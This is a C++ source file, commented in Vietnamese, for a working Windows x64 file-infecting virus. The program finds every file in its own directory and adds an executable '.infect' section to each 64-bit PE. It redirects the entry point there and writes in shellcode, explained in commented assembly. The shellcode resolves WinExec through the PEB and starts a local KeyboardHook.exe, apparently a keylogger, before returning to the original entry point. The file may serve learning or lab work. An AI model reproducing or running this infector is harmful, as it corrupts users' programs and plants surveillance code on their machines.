#include <stdio.h>
#include <windows.h>
#include <iostream>
#include <string>
#include <vector>

// Kích thước section mới
#define NEW_SECTION_SIZE 2048

//Hàm căn chỉnh dữ liệu để trở thành một file PE hợp lệ
// Tính toán địa chỉ bắt đầu của phần tử tiếp theo, có làm tròn lên theo bội số của align
DWORD alignment(DWORD size, DWORD align, DWORD addr) {
	if (!(size % align))
		return addr + size;

	return addr + (size / align + 1) * align;
}

// Hàm tiêm mã độc
BOOL infect(const wchar_t*, const char*);

VOID run() {
	HANDLE inf_files; // Duyệt các file để tiêm mã độc
	WIN32_FIND_DATAW directory; // Cấu trúc để lưu thông tin file
	wchar_t file_name_buffer[MAX_PATH]; // Bộ đệm để lưu tên file
	std::vector<std::wstring> file_names;

	int getfilename = GetModuleFileName(NULL, file_name_buffer, MAX_PATH); // Lấy tên file thực thi hiện tại của chương trình

	// Nếu lấy tên file thành công, tìm kiếm các file trong cùng folder
	if (getfilename) {
		std::wstring direct_path(file_name_buffer); // chuyển đổi tên file sang wstring
		std::wstring orig_file = direct_path; // Lưu lại tên file gốc để tránh tiêm mã độc vào chính nó

		// Cắt tên file để lấy thư mục + thêm dấu '*' tìm tất cả các file trong folder
        size_t last_slash = direct_path.find_last_of(L"\\/");
        if (last_slash != std::wstring::npos) {
            direct_path = direct_path.substr(0, last_slash + 1) + L"*";
        }

		// Lấy danh sách các file trong thư mục
		inf_files = ::FindFirstFileW(direct_path.c_str(), &directory); // Tìm file đầu tiên
        if (inf_files != INVALID_HANDLE_VALUE) {
            do {
				// Bỏ qua folder, chỉ lấy các file
                if (!(directory.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
                    file_names.push_back(directory.cFileName); 
                }
            } while (::FindNextFileW(inf_files, &directory));
            ::FindClose(inf_files);
        }
        direct_path.pop_back(); // Xóa dấu '*' ở cuối

        for (const auto& file_name : file_names) {
            std::wstring full_path = direct_path + file_name;
            if (full_path != orig_file) {
                wprintf(L"Attempting to infect %s\n", file_name.c_str());
				// Gọi hàm infect với đường dẫn file mục tiêu và tên section ".infect"
                if (infect(full_path.c_str(), ".infect"))
                    wprintf(L"Successfully infected!\n");
                else
                    wprintf(L"Failed to infect.\n");
            }
        }
    }
}

BOOL infect(const wchar_t* file_name, const char* section_name) {
    // 1. Mở file mục tiêu với quyền đọc/ghi
    HANDLE inFile = CreateFileW(file_name, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (inFile == INVALID_HANDLE_VALUE) {
        std::cerr << "[-] Khong the mo file muc tieu!\n";
        return false;
    }

    // 2. Đọc nội dung file vào bộ nhớ
    LARGE_INTEGER fileSize{};
    if (!GetFileSizeEx(inFile, &fileSize) || fileSize.QuadPart == 0) {
        std::cerr << "[-] Khong the lay kich thuoc file!\n";
        CloseHandle(inFile);
        return false;
    }

    std::vector<BYTE> fileData(static_cast<size_t>(fileSize.QuadPart));
    DWORD bytesRead = 0;
    if (!ReadFile(inFile, fileData.data(), static_cast<DWORD>(fileData.size()), &bytesRead, NULL)) {
        std::cerr << "[-] Loi doc du lieu file vao bo nho!\n";
        CloseHandle(inFile);
        return false;
    }

	uintptr_t baseAddr = reinterpret_cast<uintptr_t>(fileData.data()); // Lấy địa chỉ cơ sở của dữ liệu file trong bộ nhớ

    // 3. Trỏ tới DOS Header và kiểm tra chữ ký "MZ"
    auto dosHeader = reinterpret_cast<PIMAGE_DOS_HEADER>(baseAddr);
    if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) {
        std::cerr << "[-] DOS Header khong hop le!\n";
        CloseHandle(inFile);
        return false;
    }

    // 4. Trỏ tới NT Headers (64-bit) và kiểm tra chữ ký "PE\0\0"
    auto ntHeaders = reinterpret_cast<PIMAGE_NT_HEADERS64>(baseAddr + dosHeader->e_lfanew);
    if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) {
        std::cerr << "[-] NT Headers khong hop le!\n";
        CloseHandle(inFile);
        return false;
    }

    // 5. Xác thực kiến trúc PE32+ (64-bit, Magic == 0x20B)
    auto& fileHeader = ntHeaders->FileHeader;
    auto& optionalHeader = ntHeaders->OptionalHeader;
    if (optionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        std::cerr << "[-] File khong phai dinh dang 64-bit (PE32+), bo qua!\n";
        CloseHandle(inFile);
        return false;
    }

    // 6. Xác định vị trí Section cuối cùng và khởi tạo Section mới
    auto firstSection = IMAGE_FIRST_SECTION(ntHeaders);

	// Kiểm tra file đã bị inject 
    for (WORD i = 0; i < fileHeader.NumberOfSections; ++i) {
        if (std::strncmp(reinterpret_cast<const char*>(firstSection[i].Name), section_name, IMAGE_SIZEOF_SHORT_NAME) == 0) {
            CloseHandle(inFile);
            return false;
        }
    }

    auto lastSection = &firstSection[fileHeader.NumberOfSections - 1];
    auto newSection = &firstSection[fileHeader.NumberOfSections];

	// Kiểm tra xem đủ chỗ trong PE Header để thêm Section mới
    uintptr_t newHeaderEndOffset = reinterpret_cast<uintptr_t>(newSection + 1) - baseAddr;
    if (newHeaderEndOffset > optionalHeader.SizeOfHeaders) {
        std::cerr << "[-] Khong du cho trong trong PE Header de them section moi!\n";
        CloseHandle(inFile);
        return false;
    }

	ZeroMemory(newSection, sizeof(IMAGE_SECTION_HEADER)); // Khởi tạo Section mới với giá trị 0
	std::memcpy(newSection->Name, section_name, std::min<size_t>(std::strlen(section_name), IMAGE_SIZEOF_SHORT_NAME)); // Sao chép tên section mới vào trường Name

	// 7. Cập nhật thông số cho Section mới
	DWORD lastVirtualSize = (std::max)(lastSection->Misc.VirtualSize, lastSection->SizeOfRawData); // Kích thước ảo của section cuối cùng
	newSection->Misc.VirtualSize = alignment(NEW_SECTION_SIZE, optionalHeader.SectionAlignment, 0); // Kích thước ảo của section mới
	newSection->VirtualAddress = alignment(lastVirtualSize, optionalHeader.SectionAlignment, lastSection->VirtualAddress); // Địa chỉ ảo của section mới
	newSection->SizeOfRawData = alignment(NEW_SECTION_SIZE, optionalHeader.FileAlignment, 0); // Kích thước dữ liệu thô của section mới

    // Địa chỉ dữ liệu thô của section mới
	DWORD rawEnd = (std::max)(lastSection->PointerToRawData + lastSection->SizeOfRawData, static_cast<DWORD>(fileData.size()));
    newSection->PointerToRawData = alignment(0, optionalHeader.FileAlignment, rawEnd);

	newSection->Characteristics = IMAGE_SCN_MEM_EXECUTE | IMAGE_SCN_MEM_READ | IMAGE_SCN_MEM_WRITE | IMAGE_SCN_CNT_CODE; // 0xE0000020 -- có thể thực thi, đọc, ghi và chứa code

	optionalHeader.SizeOfImage = newSection->VirtualAddress + newSection->Misc.VirtualSize; // Cập nhật SizeOfImage
	fileHeader.NumberOfSections += 1; // Tăng số lượng section lên 1

	// optionalHeader.DllCharacteristics &= ~IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE; // Tắt ASLR (Address Space Layout Randomization) để đảm bảo địa chỉ section mới không bị thay đổi khi nạp vào bộ nhớ
	//uintptr_t originalEntryPoint = optionalHeader.ImageBase + optionalHeader.AddressOfEntryPoint; // Lưu lại địa chỉ Entry Point gốc

	DWORD originalEntryPointRVA = optionalHeader.AddressOfEntryPoint; // Lưu lại RVA của Entry Point gốc
	optionalHeader.AddressOfEntryPoint = newSection->VirtualAddress; // Cập nhật Entry Point trỏ tới section mới

    // 8. Mở rộng kích thước file trên đĩa (EOF) và ghi lại phần Header đã chỉnh sửa
    SetFilePointer(inFile, newSection->PointerToRawData + newSection->SizeOfRawData, NULL, FILE_BEGIN);
    SetEndOfFile(inFile); 

	SetFilePointer(inFile, 0, NULL, FILE_BEGIN); // Quay lại đầu file
	WriteFile(inFile, fileData.data(), static_cast<DWORD>(fileData.size()), NULL, NULL); // Ghi lại chỉnh sửa vào file

    // 9. Mảng byte Shellcode 64-bit
    std::vector<BYTE> shellcode = {
        // Lưu thanh ghi & căn chỉnh Stack 16-byte
                0x50, 0x53, 0x51, 0x52, 0x56, 0x57,             // push rax, rbx, rcx, rdx, rsi, rdi
                0x41, 0x50, 0x41, 0x51, 0x41, 0x52, 0x41, 0x53, // push r8, r9, r10, r11
                0x48, 0x83, 0xEC, 0x28,                         // sub rsp, 0x28

                // Duyệt PEB x64 lấy DllBase của kernel32.dll
                0x65, 0x48, 0x8B, 0x04, 0x25, 0x60, 0x00, 0x00, 0x00, // mov rax, gs:[0x60]
                0x48, 0x8B, 0x40, 0x18,                         // mov rax, [rax + 0x18]
                0x48, 0x8B, 0x40, 0x20,                         // mov rax, [rax + 0x20]
                0x48, 0x8B, 0x00,                               // mov rax, [rax]
                0x48, 0x8B, 0x00,                               // mov rax, [rax]
                0x48, 0x8B, 0x58, 0x20,                         // mov rbx, [rax + 0x20]

                // Đọc Export Directory của kernel32.dll
                0x8B, 0x43, 0x3C,                               // mov eax, [rbx + 0x3C]
                0x8B, 0xBC, 0x03, 0x88, 0x00, 0x00, 0x00,       // mov edi, [rbx + rax + 0x88]
                0x48, 0x01, 0xDF,                               // add rdi, rbx
                0x8B, 0x4F, 0x18,                               // mov ecx, [rdi + 0x18]
                0x8B, 0x57, 0x20,                               // mov edx, [rdi + 0x20]
                0x48, 0x01, 0xDA,                               // add rdx, rbx

                // Vòng lặp tìm hàm "WinExec"
                0xFF, 0xC9,                                     // dec ecx
                0x8B, 0x34, 0x8A,                               // mov esi, [rdx + rcx * 4]
                0x48, 0x01, 0xDE,                               // add rsi, rbx
                0x81, 0x3E, 0x57, 0x69, 0x6E, 0x45,             // cmp dword ptr [rsi], "WinE"
                0x75, 0xF0,                                     // jne find_winexec
                0x81, 0x7E, 0x04, 0x78, 0x65, 0x63, 0x00,       // cmp dword ptr [rsi + 4], "xec\0"
                0x75, 0xE7,                                     // jne find_winexec

                // Lấy VA của WinExec đưa vào RAX
                0x8B, 0x57, 0x24,                               // mov edx, [rdi + 0x24]
                0x48, 0x01, 0xDA,                               // add rdx, rbx
                0x0F, 0xB7, 0x0C, 0x4A,                         // movzx ecx, word ptr [rdx + rcx * 2]
                0x8B, 0x57, 0x1C,                               // mov edx, [rdi + 0x1C]
                0x48, 0x01, 0xDA,                               // add rdx, rbx
                0x8B, 0x04, 0x8A,                               // mov eax, [rdx + rcx * 4]
                0x48, 0x01, 0xD8,                               // add rax, rbx

                // Gọi WinExec(cmd_path, 1)
                0x48, 0x8D, 0x0D, 0x1E, 0x00, 0x00, 0x00,       // lea rcx, [rip + 0x1E] (trỏ tới ngay sau lệnh jmp)
                0xBA, 0x01, 0x00, 0x00, 0x00,                   // mov edx, 1 (SW_SHOWNORMAL)
                0xFF, 0xD0,                                     // call rax

                // Khôi phục Stack & thanh ghi
                0x48, 0x83, 0xC4, 0x28,                         // add rsp, 0x28
                0x41, 0x5B, 0x41, 0x5A, 0x41, 0x59, 0x41, 0x58, // pop r11, r10, r9, r8
                0x5F, 0x5E, 0x5A, 0x59, 0x5B, 0x58,             // pop rdi, rsi, rdx, rcx, rbx, rax

                // Offset 0x92: Nhảy tương đối 32-bit (jmp rel32) về OEP
                0xE9, 0x00, 0x00, 0x00, 0x00                    // jmp <rel32_to_OEP> (kết thúc tại offset 0x97)
    };

    //    start:
    //    ; 1. Bảo toàn thanh ghi & căn chỉnh Stack (tại Entry Point)
    //    push rax
    //    push rbx
    //    push rcx
    //    push rdx
    //    push rsi
    //    push rdi
    //    push r8
    //    push r9
    //    push r10
    //    push r11
    //    sub rsp, 0x28; 10 lần push(80 byte) + 0x28 (40 byte) -- Mở rộng stack thêm 32 bytes trống và 8 bytes padding

    //    ; 2. Lấy địa chỉ DllBase của kernel32.dll qua PEB x64
    //    mov rax, gs: [0x60] ; Trỏ tới PEB(x64 dùng GS : [60h])
    //    mov rax, [rax + 0x18]; PEB->Ldr
    //    mov rax, [rax + 0x20]; InMemoryOrderModuleList(module 1: file exe)
    //    mov rax, [rax]; module 2: ntdll.dll
    //    mov rax, [rax]; module 3: kernel32.dll
    //    mov rbx, [rax + 0x20]; RBX = DllBase của kernel32.dll

    //    ; 3. Phân tích Export Table của kernel32.dll
	//    mov eax, [rbx + 0x3C]; e_lfanew -> RVA của NT Headers
    //    mov edi, [rbx + rax + 0x88]; Export Directory RVA(offset 0x88 trên PE32+)
    //    add rdi, rbx; Export Directory VA
    //    mov ecx, [rdi + 0x18]; NumberOfNames
    //    mov edx, [rdi + 0x20]; AddressOfNames RVA
    //    add rdx, rbx; AddressOfNames VA

    //    find_winexec : 
	//    dec ecx       --> Duyệt từ cuối mảng RVA tên hàm về đầu mảng
    //    mov esi, [rdx + rcx * 4]; RVA tên hàm
    //    add rsi, rbx; VA tên hàm
    //    cmp dword[rsi], 0x456E6957; So sánh "WinE"
    //    jne find_winexec
    //    cmp dword[rsi + 4], 0x00636578; So sánh "xec\0"
    //    jne find_winexec

    //    ; 4. Lấy địa chỉ thực(VA) của hàm WinExec vào RAX
    //    mov edx, [rdi + 0x24]; AddressOfNameOrdinals RVA
    //    add rdx, rbx;         AddressOfNameOrdinals VA
    //    movzx ecx, word[rdx + rcx * 2]; Ordinal của WinExec
    //    mov edx, [rdi + 0x1C]; AddressOfFunctions RVA
    //    add rdx, rbx;          AddressOfFunctions VA
    //    mov eax, [rdx + rcx * 4]; RVA của WinExec
    //    add rax, rbx; RAX = VA của WinExec

    //    ; 5. Nạp đường dẫn bằng định địa chỉ tương đối RIP và gọi WinExec(path, 1)
    //    lea rcx, [rel cmd_path]; Tham số 1 (RCX) : địa chỉ chuỗi đường dẫn
    //    mov edx, 1; Tham số 2 (RDX) : SW_SHOWNORMAL(đổi thành 0 nếu chạy ẩn)
    //    call rax; Gọi WinExec

    //    ; 6. Khôi phục Stack, thanh ghi và nhảy tương đối(rel32) về OEP
    //    add rsp, 0x28
    //    pop r11
    //    pop r10
    //    pop r9
    //    pop r8
    //    pop rdi
    //    pop rsi
    //    pop rdx
    //    pop rcx
    //    pop rbx
    //    pop rax

    //    jmp rel32_oep; Nhảy tương đối 32 - bit có dấu(±2GB) về OEP không cần ImageBase

    //    cmd_path :
    //db "C:\Users\Cuong\source\repo\Hook_UserMode\x64\Release\KeyboardHook.exe", 0

    // Tính toán và ghi khoảng cách tương đối (rel32) cho lệnh jmp ở cuối shellcode
    constexpr size_t jmpInstructionEndOffset = 0x97; // 151 byte
	DWORD nextInstructionRVA = newSection->VirtualAddress + static_cast<DWORD>(jmpInstructionEndOffset); // RVA của lệnh tiếp theo sau jmp
	int32_t relativeOffsetToOEP = static_cast<int32_t>(originalEntryPointRVA - nextInstructionRVA); // Tính toán rel32 = OEP - (RVA của lệnh tiếp theo sau jmp)

	std::memcpy(&shellcode[0x93], &relativeOffsetToOEP, sizeof(relativeOffsetToOEP)); // Ghi rel32 vào lệnh jmp ở offset 0x93 (sau 1 byte opcode E9)

    // Nối chuỗi đường dẫn tại offset 0x97 (khớp với lea rcx, [rip + 0x1E])
    const std::string targetExe = R"(cmd.exe /c start "" "C:\Users\Cuong\source\repo\Hook_UserMode\x64\Release\KeyboardHook.exe")";
    shellcode.insert(shellcode.end(), targetExe.begin(), targetExe.end());
    shellcode.push_back('\0');

    // Ghi payload vào vùng dữ liệu của section mới
    SetFilePointer(inFile, newSection->PointerToRawData, NULL, FILE_BEGIN);
    WriteFile(inFile, shellcode.data(), static_cast<DWORD>(shellcode.size()), NULL, NULL);

    CloseHandle(inFile);
    return true;
}

int main(int argc, char* argv[]) {
	run();
    // system("pause");
	return 0;
}